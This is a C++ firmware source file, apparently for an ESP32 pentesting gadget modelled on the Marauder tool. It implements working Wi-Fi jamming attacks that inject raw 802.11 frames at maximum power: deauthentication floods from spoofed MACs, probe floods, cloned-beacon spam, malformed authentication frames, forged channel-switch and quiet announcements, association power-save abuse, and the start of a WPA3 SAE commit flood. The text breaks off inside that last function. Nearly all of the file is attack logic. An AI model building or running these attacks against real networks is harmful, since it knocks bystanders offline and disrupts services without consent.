#include <Arduino.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <esp_wifi.h>
#include <cstdio>
#include <cstring>
#include <WiFi.h>

#include "radio/RadioManager.h"

namespace skull {

static bool beginWifiAttackSta() {
  if (!skull::radio::ensureWifiMode(WIFI_MODE_STA)) {
    return false;
  }
  skull::radio::wifiSetPromiscuous(false);
  skull::radio::wifiSetMaxTxPower(84);
  return true;
}

static void endWifiAttack() {
  skull::radio::releaseWifi();
}

// Channel hopping for attacks (Marauder-style with configurability)
static const uint8_t attackChannelsDefault[] = {1, 6, 11};  // Standard 2.4GHz channels
static const uint8_t attackChannelsFull[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13};  // All 2.4GHz
static uint8_t attackChannelIndex = 0;
static uint8_t currentAttackChannel = 1;
static bool channelHoppingEnabled = true;  // Global flag like Marauder

// Channel hopping configuration
static const uint8_t* activeChannelList = attackChannelsDefault;
static uint8_t activeChannelCount = 3;

// Helper to cycle through attack channels (Marauder-style)
static void nextAttackChannel() {
  if (!channelHoppingEnabled) return;  // Respect the global flag
  
  currentAttackChannel = activeChannelList[attackChannelIndex];
  attackChannelIndex++;
  if (attackChannelIndex >= activeChannelCount) attackChannelIndex = 0;
  skull::radio::wifiSetChannel(currentAttackChannel);
}

// Manual channel change (Marauder-style)
void setAttackChannel(uint8_t chan) {
  if (chan >= 1 && chan <= 13) {
    currentAttackChannel = chan;
    skull::radio::wifiSetChannel(chan);
  }
}

// Enable/disable channel hopping (Marauder-style)
void setChannelHopping(bool enabled) {
  channelHoppingEnabled = enabled;
}

// Switch channel list mode (Marauder-style)
void setChannelMode(bool useFullRange) {
  if (useFullRange) {
    activeChannelList = attackChannelsFull;
    activeChannelCount = 13;
  } else {
    activeChannelList = attackChannelsDefault;
    activeChannelCount = 3;
  }
  attackChannelIndex = 0;  // Reset position
}

// Shared attack target storage (up to 32 targets)
uint8_t attackTargetBSSIDs[32][6];
char attackTargetSSIDs[32][33];
uint8_t attackTargetChannels[32];
int attackTargetCount = 0;

// Shared variables for packet crafting
static uint8_t macAddr[6];
static uint16_t seqNum = 0;
static uint8_t packetBuffer[256];

// Beacon packet template (used by AP Clone Spam)
static uint8_t beaconPacket[109] = {
    0x80, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0x00, 0x00,
    0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00,
    0xe8, 0x03,
    0x31, 0x00,
    0x00, 0x20,
    0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
    0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
    0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
    0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
    0x01, 0x08,
    0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    0x03, 0x01, 0x01,
    0x30, 0x18, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x02, 0x00,
    0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f, 0xac, 0x04,
    0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, 0x00, 0x00
};

// Helper functions
static void randomMac() {
  for (int i = 0; i < 6; i++) macAddr[i] = random(256);
}

// Target management
void clearAttackTargets() {
  attackTargetCount = 0;
  memset(attackTargetBSSIDs, 0, sizeof(attackTargetBSSIDs));
  memset(attackTargetSSIDs, 0, sizeof(attackTargetSSIDs));
  memset(attackTargetChannels, 0, sizeof(attackTargetChannels));
}

bool addAttackTarget(const uint8_t bssid[6], const char* ssid, uint8_t channel) {
  if (attackTargetCount >= 32) return false;
  memcpy(attackTargetBSSIDs[attackTargetCount], bssid, 6);
  strncpy(attackTargetSSIDs[attackTargetCount], ssid, 32);
  attackTargetSSIDs[attackTargetCount][32] = '\0';
  attackTargetChannels[attackTargetCount] = channel;
  attackTargetCount++;
  return true;
}

// ===== PROBE FLOOD =====
static bool probeFloodActive = false;
static uint32_t probeFloodPacketsSent = 0;
static uint8_t probeFloodChannel = 1;
static int probeFloodTargetIndex = 0;
static unsigned long probeFloodLastSend = 0;
static char probeFloodCurrentTarget[33] = {0};

void initProbeFlood() {
  probeFloodActive = false;
  probeFloodPacketsSent = 0;
  probeFloodTargetIndex = 0;
  probeFloodLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[PROBE FLOOD] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84); // Maximum power
  
  if (attackTargetCount > 0) {
    probeFloodChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(probeFloodChannel);
    strncpy(probeFloodCurrentTarget, attackTargetSSIDs[0], 32);
  }
  probeFloodActive = true;
  Serial.println("[PROBE FLOOD] Started");
}

void stopProbeFlood() {
  if (!probeFloodActive) return;
  probeFloodActive = false;
  endWifiAttack();
  Serial.printf("[PROBE FLOOD] Stopped. Sent %lu packets\n", probeFloodPacketsSent);
}

bool isProbeFloodActive() {
  return probeFloodActive;
}

void updateProbeFlood() {
  if (!probeFloodActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - probeFloodLastSend < 50) return;  // Match v1's 50ms
  probeFloodLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1 - cycle through 1, 6, 11
  nextAttackChannel();
  probeFloodChannel = currentAttackChannel;
  
  // Cycle through targets
  if (probeFloodTargetIndex >= attackTargetCount) probeFloodTargetIndex = 0;
  strncpy(probeFloodCurrentTarget, attackTargetSSIDs[probeFloodTargetIndex], 32);
  
  // Build probe request packet - EXACT v1 format
  memset(packetBuffer, 0, 32);
  packetBuffer[0] = 0x40; // Probe request
  packetBuffer[1] = 0x00;
  packetBuffer[2] = 0x00;
  packetBuffer[3] = 0x00;
  
  // Destination: broadcast
  memset(&packetBuffer[4], 0xFF, 6);
  
  // Source: random MAC (set in loop)
  randomMac();
  memcpy(&packetBuffer[10], macAddr, 6);
  
  // BSSID: Target AP's BSSID for stronger targeted attack
  memcpy(&packetBuffer[16], attackTargetBSSIDs[probeFloodTargetIndex], 6);
  
  // Sequence number
  packetBuffer[22] = (seqNum & 0x0f) << 4;
  packetBuffer[23] = (seqNum & 0xff0) >> 4;
  seqNum++;
  if (seqNum > 0xfff) seqNum = 0;
  
  // SSID element
  packetBuffer[24] = 0x00; // Element ID: SSID
  int ssidLen = strnlen(attackTargetSSIDs[probeFloodTargetIndex], 32);
  if (ssidLen > 32) ssidLen = 32;
  packetBuffer[25] = ssidLen; // Length
  
  if (ssidLen > 0) {
    memcpy(&packetBuffer[26], attackTargetSSIDs[probeFloodTargetIndex], ssidLen);
  }
  
  int pktLen = 26 + ssidLen;
  
  // Send burst of 8 packets - EXACT v1 approach (new random MAC each packet)
  for (int i = 0; i < 8; i++) {
    randomMac();
    memcpy(&packetBuffer[10], macAddr, 6);
    skull::radio::wifiTx80211(WIFI_IF_STA, packetBuffer, pktLen);
    probeFloodPacketsSent++;
    delayMicroseconds(500);  // Match v1's 500μs
  }
  
  probeFloodTargetIndex++;
  vTaskDelay(1);
}

uint32_t getProbeFloodPacketsSent() { return probeFloodPacketsSent; }
uint8_t getProbeFloodChannel() { return probeFloodChannel; }
int getProbeFloodTargetCount() { return attackTargetCount; }
const char* getProbeFloodCurrentTarget() { return probeFloodCurrentTarget; }

// ===== DEAUTH FLOOD =====
static bool deauthFloodActive = false;
static uint32_t deauthFloodPacketsSent = 0;
static uint8_t deauthFloodChannel = 1;
static int deauthFloodTargetIndex = 0;
static unsigned long deauthFloodLastSend = 0;
static char deauthFloodCurrentTarget[33] = {0};
static uint8_t deauthSpoofedMAC[6] = {0};  // Random spoofed MAC for diversity

void initDeauthFlood() {
  deauthFloodActive = false;
  deauthFloodPacketsSent = 0;
  deauthFloodTargetIndex = 0;
  deauthFloodLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[DEAUTH FLOOD] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84); // Maximum power
  
  if (attackTargetCount > 0) {
    deauthFloodChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(deauthFloodChannel);
    strncpy(deauthFloodCurrentTarget, attackTargetSSIDs[0], 32);
  }
  deauthFloodActive = true;
  Serial.println("[DEAUTH FLOOD] Started - multi-device spoofing on all channels");
}

void stopDeauthFlood() {
  if (!deauthFloodActive) return;
  deauthFloodActive = false;
  endWifiAttack();
  Serial.printf("[DEAUTH FLOOD] Stopped. Sent %lu packets\n", deauthFloodPacketsSent);
}

bool isDeauthFloodActive() {
  return deauthFloodActive;
}

void updateDeauthFlood() {
  if (!deauthFloodActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - deauthFloodLastSend < 20) return;  // Match v1's 20ms
  deauthFloodLastSend = currentTime;
  
  // ATTACK ALL 13 CHANNELS instead of just 1, 6, 11
  // Cycle through channels 1-13
  static uint8_t channelCycle = 0;
  deauthFloodChannel = (channelCycle % 13) + 1;  // Channels 1-13
  channelCycle++;
  skull::radio::wifiSetChannel(deauthFloodChannel);
  
  // Cycle through targets
  if (deauthFloodTargetIndex >= attackTargetCount) deauthFloodTargetIndex = 0;
  strncpy(deauthFloodCurrentTarget, attackTargetSSIDs[deauthFloodTargetIndex], 32);
  
  // Check if BSSID is valid
  bool validBSSID = false;
  for (int i = 0; i < 6; i++) {
    if (attackTargetBSSIDs[deauthFloodTargetIndex][i] != 0) {
      validBSSID = true;
      break;
    }
  }
  
  if (!validBSSID) {
    deauthFloodTargetIndex++;
    return;
  }
  
  // Build deauth packet - EXACT v1 format
  uint8_t deauthPacket[26];
  memset(deauthPacket, 0, 26);
  
  // Frame Control: Deauth = 0xC0, 0x00
  deauthPacket[0] = 0xC0;
  deauthPacket[1] = 0x00;
  
  // Duration
  deauthPacket[2] = 0x3A;
  deauthPacket[3] = 0x01;
  
  // Receiver: broadcast
  memset(&deauthPacket[4], 0xFF, 6);
  
  // Sender: SPOOFED MAC ADDRESS (not AP's BSSID) - make each burst use different MAC
  // Randomize sender MAC for each burst of 10 packets to look like different devices
  deauthSpoofedMAC[0] = (esp_random() & 0xFE) | 0x02;  // Locally administered
  deauthSpoofedMAC[1] = esp_random() & 0xFF;
  deauthSpoofedMAC[2] = esp_random() & 0xFF;
  deauthSpoofedMAC[3] = esp_random() & 0xFF;
  deauthSpoofedMAC[4] = esp_random() & 0xFF;
  deauthSpoofedMAC[5] = esp_random() & 0xFF;
  memcpy(&deauthPacket[10], attackTargetBSSIDs[deauthFloodTargetIndex], 6);
  
  // BSSID: AP BSSID (target)
  memcpy(&deauthPacket[16], attackTargetBSSIDs[deauthFloodTargetIndex], 6);
  
  // Sequence number
  deauthPacket[22] = (seqNum & 0x0f) << 4;
  deauthPacket[23] = (seqNum & 0xff0) >> 4;
  seqNum++;
  if (seqNum > 0xfff) seqNum = 0;
  
  // Reason code
  deauthPacket[24] = 0x02;
  deauthPacket[25] = 0x00;
  
  // Send burst of 10 packets with SPOOFED sender - EXACT v1 approach but with fake MAC
  for (int i = 0; i < 10; i++) {
    skull::radio::wifiTx80211(WIFI_IF_STA, deauthPacket, 26);
    deauthFloodPacketsSent++;
    delayMicroseconds(50);  // Match v1's 50μs
  }
  
  deauthFloodTargetIndex++;
  vTaskDelay(1);
}

uint32_t getDeauthFloodPacketsSent() { return deauthFloodPacketsSent; }
uint8_t getDeauthFloodChannel() { return deauthFloodChannel; }
int getDeauthFloodTargetCount() { return attackTargetCount; }
const char* getDeauthFloodCurrentTarget() { return deauthFloodCurrentTarget; }

// ===== AP CLONE SPAM =====
static bool apCloneSpamActive = false;
static uint32_t apCloneSpamPacketsSent = 0;
static uint8_t apCloneSpamChannel = 1;
static int apCloneSpamTargetIndex = 0;
static int apCloneSpamVariation = 0;
static unsigned long apCloneSpamLastSend = 0;

void initAPCloneSpam() {
  apCloneSpamActive = false;
  apCloneSpamPacketsSent = 0;
  apCloneSpamTargetIndex = 0;
  apCloneSpamVariation = 0;
  apCloneSpamLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!skull::radio::ensureWifiMode(WIFI_MODE_AP)) {
    Serial.println("[AP CLONE SPAM] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84); // Maximum power
  
  if (attackTargetCount > 0) {
    apCloneSpamChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(apCloneSpamChannel);
  }
  apCloneSpamActive = true;
  Serial.println("[AP CLONE SPAM] Started");
}

void stopAPCloneSpam() {
  if (!apCloneSpamActive) return;
  apCloneSpamActive = false;
  endWifiAttack();
  Serial.printf("[AP CLONE SPAM] Stopped. Sent %lu packets\n", apCloneSpamPacketsSent);
}

bool isAPCloneSpamActive() {
  return apCloneSpamActive;
}

void updateAPCloneSpam() {
  if (!apCloneSpamActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - apCloneSpamLastSend < 30) return;
  apCloneSpamLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1
  nextAttackChannel();
  apCloneSpamChannel = currentAttackChannel;
  
  // Cycle through targets
  if (apCloneSpamTargetIndex >= attackTargetCount) {
    apCloneSpamTargetIndex = 0;
    apCloneSpamVariation++;
    if (apCloneSpamVariation >= 10) apCloneSpamVariation = 0; // 10 clones per AP
  }
  
  int baseLen = strnlen(attackTargetSSIDs[apCloneSpamTargetIndex], 15);
  if (baseLen > 15) baseLen = 15;
  
  // Build beacon with random MAC
  randomMac();
  memcpy(&beaconPacket[10], macAddr, 6);  // Source MAC
  memcpy(&beaconPacket[16], macAddr, 6);  // BSSID
  
  // Build SSID with spaces for variation
  memset(&beaconPacket[38], 0, 32);
  memcpy(&beaconPacket[38], attackTargetSSIDs[apCloneSpamTargetIndex], baseLen);
  
  int finalLen = baseLen + apCloneSpamVariation;
  if (finalLen > 32) finalLen = 32;
  for (int s = 0; s < apCloneSpamVariation && (baseLen + s) < 32; s++) {
    beaconPacket[38 + baseLen + s] = ' ';
  }
  
  beaconPacket[37] = finalLen;
  beaconPacket[83] = currentAttackChannel;  // Use hopped channel
  
  // Update sequence number
  beaconPacket[22] = (seqNum & 0x0f) << 4;
  beaconPacket[23] = (seqNum & 0xff0) >> 4;
  seqNum++;
  if (seqNum > 0xfff) seqNum = 0;
  
  // Send burst of beacons
  for (int burst = 0; burst < 5; burst++) {
    skull::radio::wifiTx80211(WIFI_IF_AP, beaconPacket, sizeof(beaconPacket));
    apCloneSpamPacketsSent++;
    delayMicroseconds(700);
  }
  
  apCloneSpamTargetIndex++;
  vTaskDelay(1);
}

uint32_t getAPCloneSpamPacketsSent() { return apCloneSpamPacketsSent; }
uint8_t getAPCloneSpamChannel() { return apCloneSpamChannel; }
int getAPCloneSpamTargetCount() { return attackTargetCount; }

// ===== BAD MSG ATTACK =====
static bool badMsgActive = false;
static uint32_t badMsgPacketsSent = 0;
static uint8_t badMsgChannel = 1;
static int badMsgTargetIndex = 0;
static unsigned long badMsgLastSend = 0;

void initBadMsg() {
  badMsgActive = false;
  badMsgPacketsSent = 0;
  badMsgTargetIndex = 0;
  badMsgLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[BAD MSG] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84);
  
  if (attackTargetCount > 0) {
    badMsgChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(badMsgChannel);
  }
  badMsgActive = true;
  Serial.println("[BAD MSG] Started");
}

void stopBadMsg() {
  if (!badMsgActive) return;
  badMsgActive = false;
  endWifiAttack();
  Serial.printf("[BAD MSG] Stopped. Sent %lu packets\n", badMsgPacketsSent);
}

bool isBadMsgActive() { return badMsgActive; }

void updateBadMsg() {
  if (!badMsgActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - badMsgLastSend < 50) return;
  badMsgLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1
  nextAttackChannel();
  badMsgChannel = currentAttackChannel;
  
  if (badMsgTargetIndex >= attackTargetCount) badMsgTargetIndex = 0;
  
  // Send burst of DIVERSE malformed auth frames
  for (int burst = 0; burst < 6; burst++) {
    // Build malformed authentication frame
    memset(packetBuffer, 0, 32);
    packetBuffer[0] = 0xB0; // Auth frame
    packetBuffer[1] = 0x00;
    packetBuffer[2] = 0x3A;
    packetBuffer[3] = 0x01;
    
    // Destination: AP
    memcpy(&packetBuffer[4], attackTargetBSSIDs[badMsgTargetIndex], 6);
    // Source: UNIQUE random client for each packet
    randomMac();
    memcpy(&packetBuffer[10], macAddr, 6);
    // BSSID: AP
    memcpy(&packetBuffer[16], attackTargetBSSIDs[badMsgTargetIndex], 6);
    
    // Sequence (UNIQUE)
    packetBuffer[22] = (seqNum & 0x0f) << 4;
    packetBuffer[23] = (seqNum & 0xff0) >> 4;
    seqNum++;
    if (seqNum > 0xfff) seqNum = 0;
    
    // Vary malformed auth body per packet
    if (burst % 3 == 0) {
      // Type 1: Invalid algorithm
      packetBuffer[24] = 0xFF;
      packetBuffer[25] = 0xFF;
      packetBuffer[26] = 0x01;
      packetBuffer[27] = 0x00;
      packetBuffer[28] = 0x00;
      packetBuffer[29] = 0x00;
    } else if (burst % 3 == 1) {
      // Type 2: Invalid transaction sequence
      packetBuffer[24] = 0x00;
      packetBuffer[25] = 0x00;
      packetBuffer[26] = 0xFF;
      packetBuffer[27] = 0xFF;
      packetBuffer[28] = 0x00;
      packetBuffer[29] = 0x00;
    } else {
      // Type 3: All invalid
      packetBuffer[24] = 0xFF;
      packetBuffer[25] = 0xFF;
      packetBuffer[26] = 0xFF;
      packetBuffer[27] = 0xFF;
      packetBuffer[28] = 0xFF;
      packetBuffer[29] = 0xFF;
    }
    
    skull::radio::wifiTx80211(WIFI_IF_STA, packetBuffer, 30);
    badMsgPacketsSent++;
    delayMicroseconds(300);
  }
  
  badMsgTargetIndex++;
  vTaskDelay(1);
}

uint32_t getBadMsgPacketsSent() { return badMsgPacketsSent; }
uint8_t getBadMsgChannel() { return badMsgChannel; }

// ===== CHANNEL SWITCH ATTACK =====
static bool channelSwitchActive = false;
static uint32_t channelSwitchPacketsSent = 0;
static uint8_t channelSwitchChannel = 1;
static int channelSwitchTargetIndex = 0;
static unsigned long channelSwitchLastSend = 0;

void initChannelSwitch() {
  channelSwitchActive = false;
  channelSwitchPacketsSent = 0;
  channelSwitchTargetIndex = 0;
  channelSwitchLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[CHANNEL SWITCH] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84);
  
  if (attackTargetCount > 0) {
    channelSwitchChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(channelSwitchChannel);
  }
  channelSwitchActive = true;
  Serial.println("[CHANNEL SWITCH] Started");
}

void stopChannelSwitch() {
  if (!channelSwitchActive) return;
  channelSwitchActive = false;
  endWifiAttack();
  Serial.printf("[CHANNEL SWITCH] Stopped. Sent %lu packets\n", channelSwitchPacketsSent);
}

bool isChannelSwitchActive() { return channelSwitchActive; }

void updateChannelSwitch() {
  if (!channelSwitchActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - channelSwitchLastSend < 80) return;
  channelSwitchLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1
  nextAttackChannel();
  channelSwitchChannel = currentAttackChannel;
  
  if (channelSwitchTargetIndex >= attackTargetCount) channelSwitchTargetIndex = 0;
  
  // Send burst of DIVERSE Channel Switch Announcement frames
  for (int burst = 0; burst < 8; burst++) {
    // Build Channel Switch Announcement frame
    memset(packetBuffer, 0, 32);
    packetBuffer[0] = 0xD0; // Action frame
    packetBuffer[1] = 0x00;
    packetBuffer[2] = 0x3A;
    packetBuffer[3] = 0x01;
    
    // Broadcast
    memset(&packetBuffer[4], 0xFF, 6);
    // Source: RANDOM spoofed MAC (not AP BSSID) - multiple device appearance
    randomMac();
    memcpy(&packetBuffer[10], macAddr, 6);
    // BSSID: AP
    memcpy(&packetBuffer[16], attackTargetBSSIDs[channelSwitchTargetIndex], 6);
    
    // Sequence (UNIQUE)
    packetBuffer[22] = (seqNum & 0x0f) << 4;
    packetBuffer[23] = (seqNum & 0xff0) >> 4;
    seqNum++;
    if (seqNum > 0xfff) seqNum = 0;
    
    // Action frame body: Channel Switch (vary channel per packet)
    packetBuffer[24] = 0x00; // Category: Spectrum Management
    packetBuffer[25] = 0x04; // Action: Channel Switch
    packetBuffer[26] = 0x25; // Element ID: Channel Switch
    packetBuffer[27] = 0x03; // Length
    packetBuffer[28] = 0x01; // Mode: 1 (no transmissions)
    packetBuffer[29] = 1 + (burst % 11); // Cycle through channels 1-11
    packetBuffer[30] = burst % 4; // Vary count: 0-3
    
    skull::radio::wifiTx80211(WIFI_IF_STA, packetBuffer, 31);
    channelSwitchPacketsSent++;
    delayMicroseconds(300);
  }
  
  channelSwitchTargetIndex++;
  vTaskDelay(1);
}

uint32_t getChannelSwitchPacketsSent() { return channelSwitchPacketsSent; }
uint8_t getChannelSwitchChannel() { return channelSwitchChannel; }

// ===== QUIET ATTACK =====
static bool quietAttackActive = false;
static uint32_t quietAttackPacketsSent = 0;
static uint8_t quietAttackChannel = 1;
static int quietAttackTargetIndex = 0;
static unsigned long quietAttackLastSend = 0;

void initQuietAttack() {
  quietAttackActive = false;
  quietAttackPacketsSent = 0;
  quietAttackTargetIndex = 0;
  quietAttackLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[QUIET ATTACK] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84);
  
  if (attackTargetCount > 0) {
    quietAttackChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(quietAttackChannel);
  }
  quietAttackActive = true;
  Serial.println("[QUIET ATTACK] Started");
}

void stopQuietAttack() {
  if (!quietAttackActive) return;
  quietAttackActive = false;
  endWifiAttack();
  Serial.printf("[QUIET ATTACK] Stopped. Sent %lu packets\n", quietAttackPacketsSent);
}

bool isQuietAttackActive() { return quietAttackActive; }

void updateQuietAttack() {
  if (!quietAttackActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - quietAttackLastSend < 70) return;
  quietAttackLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1
  nextAttackChannel();
  quietAttackChannel = currentAttackChannel;
  
  if (quietAttackTargetIndex >= attackTargetCount) quietAttackTargetIndex = 0;
  
  // Send burst of DIVERSE Quiet element frames
  for (int burst = 0; burst < 7; burst++) {
    // Build Quiet element frame
    memset(packetBuffer, 0, 34);
    packetBuffer[0] = 0xD0; // Action frame
    packetBuffer[1] = 0x00;
    packetBuffer[2] = 0x3A;
    packetBuffer[3] = 0x01;
    
    // Broadcast
    memset(&packetBuffer[4], 0xFF, 6);
    // Source: RANDOM spoofed MAC (not AP BSSID) - multiple device appearance
    randomMac();
    memcpy(&packetBuffer[10], macAddr, 6);
    // BSSID: AP
    memcpy(&packetBuffer[16], attackTargetBSSIDs[quietAttackTargetIndex], 6);
    
    // Sequence (UNIQUE)
    packetBuffer[22] = (seqNum & 0x0f) << 4;
    packetBuffer[23] = (seqNum & 0xff0) >> 4;
    seqNum++;
    if (seqNum > 0xfff) seqNum = 0;
    
    // Quiet element (vary parameters per packet)
    packetBuffer[24] = 0x00; // Category: Spectrum Management
    packetBuffer[25] = 0x06; // Action: Quiet
    packetBuffer[26] = 0x28; // Element ID: Quiet
    packetBuffer[27] = 0x06; // Length
    packetBuffer[28] = 0x01; // Count
    packetBuffer[29] = 0x01; // Period
    // Duration (vary per packet)
    packetBuffer[30] = 0xF0 + (burst % 8); // Duration high byte
    packetBuffer[31] = 0xFF; // Duration low byte
    packetBuffer[32] = burst % 16; // Offset (vary)
    packetBuffer[33] = 0x00;
    
    skull::radio::wifiTx80211(WIFI_IF_STA, packetBuffer, 34);
    quietAttackPacketsSent++;
    delayMicroseconds(350);
  }
  
  quietAttackTargetIndex++;
  vTaskDelay(1);
}

uint32_t getQuietAttackPacketsSent() { return quietAttackPacketsSent; }
uint8_t getQuietAttackChannel() { return quietAttackChannel; }

// ===== ASSOC SLEEP ATTACK =====
static bool assocSleepActive = false;
static uint32_t assocSleepPacketsSent = 0;
static uint8_t assocSleepChannel = 1;
static int assocSleepTargetIndex = 0;
static unsigned long assocSleepLastSend = 0;

void initAssocSleep() {
  assocSleepActive = false;
  assocSleepPacketsSent = 0;
  assocSleepTargetIndex = 0;
  assocSleepLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[ASSOC SLEEP] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);  // Don't use promiscuous mode for attacks
  skull::radio::wifiSetMaxTxPower(84);
  
  if (attackTargetCount > 0) {
    assocSleepChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(assocSleepChannel);
  }
  assocSleepActive = true;
  Serial.println("[ASSOC SLEEP] Started");
}

void stopAssocSleep() {
  if (!assocSleepActive) return;
  assocSleepActive = false;
  endWifiAttack();
  Serial.printf("[ASSOC SLEEP] Stopped. Sent %lu packets\n", assocSleepPacketsSent);
}

bool isAssocSleepActive() { return assocSleepActive; }

void updateAssocSleep() {
  if (!assocSleepActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - assocSleepLastSend < 60) return;
  assocSleepLastSend = currentTime;
  
  // HOP CHANNELS LIKE V1
  nextAttackChannel();
  assocSleepChannel = currentAttackChannel;
  
  if (assocSleepTargetIndex >= attackTargetCount) assocSleepTargetIndex = 0;
  
  // Send burst of DIVERSE association requests with power save
  for (int burst = 0; burst < 6; burst++) {
    // Build association request with power save enabled
    memset(packetBuffer, 0, 32);
    packetBuffer[0] = 0x00; // Association request
    packetBuffer[1] = 0x00;
    packetBuffer[2] = 0x3A;
    packetBuffer[3] = 0x01;
    
    // Destination: AP
    memcpy(&packetBuffer[4], attackTargetBSSIDs[assocSleepTargetIndex], 6);
    // Source: UNIQUE random client for each packet
    randomMac();
    memcpy(&packetBuffer[10], macAddr, 6);
    // BSSID: AP
    memcpy(&packetBuffer[16], attackTargetBSSIDs[assocSleepTargetIndex], 6);
    
    // Sequence (UNIQUE)
    packetBuffer[22] = (seqNum & 0x0f) << 4;
    packetBuffer[23] = (seqNum & 0xff0) >> 4;
    seqNum++;
    if (seqNum > 0xfff) seqNum = 0;
    
    // Capability: Power Management bit set (vary slightly)
    packetBuffer[24] = 0x11; // ESS + Power Save
    packetBuffer[25] = 0x10; // Power Management enabled
    // Listen interval (vary per packet)
    packetBuffer[26] = 0x00;
    packetBuffer[27] = 0x64 + (burst * 0x20); // Different listen intervals
    
    skull::radio::wifiTx80211(WIFI_IF_STA, packetBuffer, 28);
    assocSleepPacketsSent++;
    delayMicroseconds(400);
  }
  
  assocSleepTargetIndex++;
  vTaskDelay(1);
}

uint32_t getAssocSleepPacketsSent() { return assocSleepPacketsSent; }
uint8_t getAssocSleepChannel() { return assocSleepChannel; }

// ===== SAE COMMIT FLOOD (WPA3 DoS - Dragonblood) =====
static bool saeCommitFloodActive = false;
static uint32_t saeCommitFloodPacketsSent = 0;
static uint8_t saeCommitFloodChannel = 1;
static int saeCommitFloodTargetIndex = 0;
static unsigned long saeCommitFloodLastSend = 0;

void initSAECommitFlood() {
  saeCommitFloodActive = false;
  saeCommitFloodPacketsSent = 0;
  saeCommitFloodTargetIndex = 0;
  saeCommitFloodLastSend = 0;
  seqNum = 0;
  randomSeed(esp_random());
  
  if (!beginWifiAttackSta()) {
    Serial.println("[SAE COMMIT FLOOD] ERROR: Failed to set WiFi mode");
    return;
  }
  
  skull::radio::wifiSetPromiscuous(false);
  skull::radio::wifiSetMaxTxPower(84);
  
  if (attackTargetCount > 0) {
    saeCommitFloodChannel = attackTargetChannels[0];
    skull::radio::wifiSetChannel(saeCommitFloodChannel);
  }
  saeCommitFloodActive = true;
  Serial.println("[SAE COMMIT FLOOD] Started - WPA3 DoS (Dragonblood)");
}

void stopSAECommitFlood() {
  if (!saeCommitFloodActive) return;
  saeCommitFloodActive = false;
  endWifiAttack();
  Serial.printf("[SAE COMMIT FLOOD] Stopped. Sent %lu packets\n", saeCommitFloodPacketsSent);
}

bool isSAECommitFloodActive() { return saeCommitFloodActive; }

void updateSAECommitFlood() {
  if (!saeCommitFloodActive) return;
  if (attackTargetCount == 0) return;
  
  uint32_t currentTime = millis();
  if (currentTime - saeCommitFloodLastSend < 100) return;  // 100ms between bursts
  saeCommitFloodLastSend = currentTime;
  
  // Cycle through targets
